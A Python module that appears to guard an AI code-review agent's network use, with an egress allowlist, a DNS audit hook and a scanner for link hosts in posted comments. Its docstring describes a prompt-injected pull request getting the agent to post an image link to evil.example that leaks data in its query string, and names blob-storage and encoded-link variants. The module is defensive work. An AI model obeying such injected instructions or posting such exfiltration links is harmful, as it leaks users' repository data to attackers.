"""Outbound host allowlist: host matching, link scanning and a process-wide egress hook.

Two separate allowlists, because they protect against different things:

- **Egress hosts** are the hosts this process may open network connections
  to: exactly the list B's tools need (GitHub API and archive downloads, CI
  log redirects, Groq), plus loopback for the dashboard. PyPI is not listed:
  the Docker install step runs in a separate process the hook never sees.
  ``install_egress_guard`` enforces it for the whole process with a Python
  audit hook on DNS resolution, so it covers ``requests``, ``urllib``,
  ``httpx`` (the Groq SDK) and anything else, without touching B's tool code.
- **Link hosts** are the hosts that text we *post* (review comments, the
  summary, commit messages, lines added by a fix) may link to. A prompt-
  injected PR can ask the agent to post ``![x](https://evil.example/?d=...)``;
  GitHub then fetches that URL, leaking whatever was put in the query string.
  ``extract_link_hosts`` finds those hosts so the Guard can block the post.
  Posted links only need GitHub plus the read-only Python docs (lint
  comments cite PEP 8 and the stdlib docs): ``docs.python.org`` and
  ``peps.python.org`` are listed exactly, never ``*.python.org``, because
  other subdomains (the wiki, for one) host user-editable content. The CI-log hosts (``*.actions.githubusercontent.com``,
  ``*.blob.core.windows.net``) are deliberately egress-only: anyone can
  create a blob storage account and read its access logs, so allowing it in
  posted links would reopen the image-URL exfiltration path.

Patterns are exact host names, or ``*.example.com`` for any real subdomain of
example.com (one or more valid DNS labels in front, so ``evilexample.com``,
``example.com.evil.test`` and ``..example.com`` do not match). The apex
example.com itself is not matched; list it separately if wanted.

Limitation of the egress hook: it sees host names at DNS-resolution time
(``socket.getaddrinfo``/``gethostbyname``) and URLs opened by ``urllib``.
Every normal HTTP client resolves through ``getaddrinfo`` (an IP literal
too, which is then blocked unless listed), but code that calls
``socket.connect`` directly with a raw IP address is not covered.
"""
from __future__ import annotations

import html
import re
import sys
import threading
from typing import Any, Callable, Iterable
from urllib.parse import urlsplit

DEFAULT_EGRESS_HOSTS: tuple[str, ...] = (
    # B's full outbound list (src/tools/)
    "api.github.com",
    "codeload.github.com",
    "*.actions.githubusercontent.com",    # CI logs (can redirect to other subdomains)
    "*.blob.core.windows.net",            # CI log redirects (signed URLs chosen by GitHub)
    "api.groq.com",
    # loopback for the dashboard
    "localhost",
    "127.0.0.1",
    "::1",
)

# Hosts posted text may link to: GitHub plus two read-only Python doc hosts
# (see module docstring). The python.org hosts are exact, not wildcards.
DEFAULT_LINK_HOSTS: tuple[str, ...] = (
    "github.com",
    "*.github.com",                       # includes api., codeload. and gist.
    "docs.python.org",
    "peps.python.org",
)

_MAX_HOST_IN_REASON = 80
# One or more dot-separated DNS labels (letters, digits, inner hyphens).
_LABELS = re.compile(r"[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*")


def normalize_host(host: Any) -> str:
    """Lower-case host name with userinfo, port, brackets and trailing dot removed."""
    if isinstance(host, (bytes, bytearray)):
        host = bytes(host).decode("utf-8", errors="replace")
    h = str(host).strip().lower()
    h = h.rsplit("@", 1)[-1]                      # user:pass@host
    if h.startswith("["):                          # [::1]:8080
        h = h[1:].split("]", 1)[0]
    elif h.count(":") == 1:                        # host:443 (not bare IPv6)
        h = h.split(":", 1)[0]
    return h.rstrip(".")


def host_allowed(host: Any, patterns: Iterable[str]) -> bool:
    """True if ``host`` matches one of ``patterns`` (exact or ``*.suffix``)."""
    h = normalize_host(host)
    if not h:
        return False
    for raw in patterns:
        p = normalize_host(raw)
        if p.startswith("*."):
            suffix = p[1:]                         # ".example.com"
            if h.endswith(suffix) and _LABELS.fullmatch(h[:-len(suffix)]):
                return True
        elif h == p:
            return True
    return False


def short_host(host: str) -> str:
    """A host name cut to a safe length for a block reason."""
    return host if len(host) <= _MAX_HOST_IN_REASON else host[:_MAX_HOST_IN_REASON] + "..."


# scheme://authority (also scheme:\\authority, which browsers accept for http)
_SCHEME_URL = re.compile(r"(?i)\b[a-z][a-z0-9+.\-]{0,30}:[/\\]{2}([^\s/\\?#<>\"'`()\[\]{}|^]+)")
# protocol-relative //host, as in ](//evil.example/x) or src="//evil.example"
_PROTO_REL = re.compile(
    r"(?i)(?:^|(?<=[(\"'=\s<]))//([a-z0-9][a-z0-9\-]*(?:\.[a-z0-9\-]+)+)(?=[/:?#\s)\"'>]|$)")
# www.host, which GitHub autolinks without a scheme
_WWW = re.compile(r"(?i)(?<![\w.\-/@])(www\.[a-z0-9\-]+(?:\.[a-z0-9\-]+)+)")


def extract_link_hosts(text: Any) -> list[str]:
    """Hosts of every URL-like link in ``text``, normalised, in first-seen order.

    HTML entities are decoded first too, since Markdown turns
    ``https&#58;//evil.example`` into a working link.
    """
    if not isinstance(text, str) or not text:
        return []
    seen: dict[str, None] = {}
    variants = [text]
    unescaped = html.unescape(text)
    if unescaped != text:
        variants.append(unescaped)
    for t in variants:
        for rx in (_SCHEME_URL, _PROTO_REL, _WWW):
            for m in rx.finditer(t):
                h = normalize_host(m.group(1))
                if h:
                    seen.setdefault(h, None)
    return list(seen)


def check_url(url: Any, patterns: Iterable[str]) -> tuple[bool, str]:
    """(allowed, reason) for opening ``url`` under the host allowlist ``patterns``."""
    try:
        host = urlsplit(str(url)).hostname
    except ValueError:
        host = None
    if not host:
        return False, "egress_host: could not parse a host from the URL"
    if not host_allowed(host, patterns):
        return False, f"egress_host: '{short_host(normalize_host(host))}' is not on the outbound allowlist"
    return True, "ok"


# --- process-wide egress hook ------------------------------------------------

_lock = threading.Lock()
_policy: tuple[str, ...] | None = None
_on_block: Callable[[str, str], None] | None = None
_hook_installed = False

_DNS_EVENTS = frozenset({"socket.getaddrinfo", "socket.gethostbyname", "socket.gethostbyname_ex"})


class EgressBlocked(PermissionError):
    """Raised inside the process when a connection to a non-allowlisted host starts."""


def _audit(event: str, args: tuple) -> None:
    policy = _policy
    if policy is None:
        return
    if event in _DNS_EVENTS:
        host = args[0] if args else None
    elif event == "urllib.Request":
        try:
            host = urlsplit(str(args[0])).hostname
        except (ValueError, IndexError):
            host = "?"
    else:
        return
    if host is None or host == b"" or host == "":
        return  # getaddrinfo(None, port): local wildcard address, no egress
    if host_allowed(host, policy):
        return
    name = short_host(normalize_host(host))
    callback = _on_block
    if callback is not None:
        try:
            callback(event, name)
        except Exception:
            pass  # a broken callback must not turn a block into an allow
    raise EgressBlocked(f"egress blocked by Guard: host '{name}' is not on the outbound allowlist")


def install_egress_guard(
    allowed_hosts: Iterable[str] = DEFAULT_EGRESS_HOSTS,
    on_block: Callable[[str, str], None] | None = None,
) -> None:
    """Block DNS lookups (and so connections) to any host not in ``allowed_hosts``.

    Call once at start-up (in ``src/main.py``). Audit hooks cannot be removed,
    so calling it again just replaces the policy; ``uninstall_egress_guard``
    makes the hook inert. ``on_block(event, host)`` is called before raising,
    e.g. to emit a ``guard_block`` trace event.
    """
    global _policy, _on_block, _hook_installed
    with _lock:
        _policy = tuple(allowed_hosts)
        _on_block = on_block
        if not _hook_installed:
            sys.addaudithook(_audit)
            _hook_installed = True


def uninstall_egress_guard() -> None:
    """Turn the egress hook off (it stays registered but does nothing)."""
    global _policy, _on_block
    with _lock:
        _policy = None
        _on_block = None


def egress_policy() -> tuple[str, ...] | None:
    """The active egress allowlist, or None when the hook is off."""
    return _policy
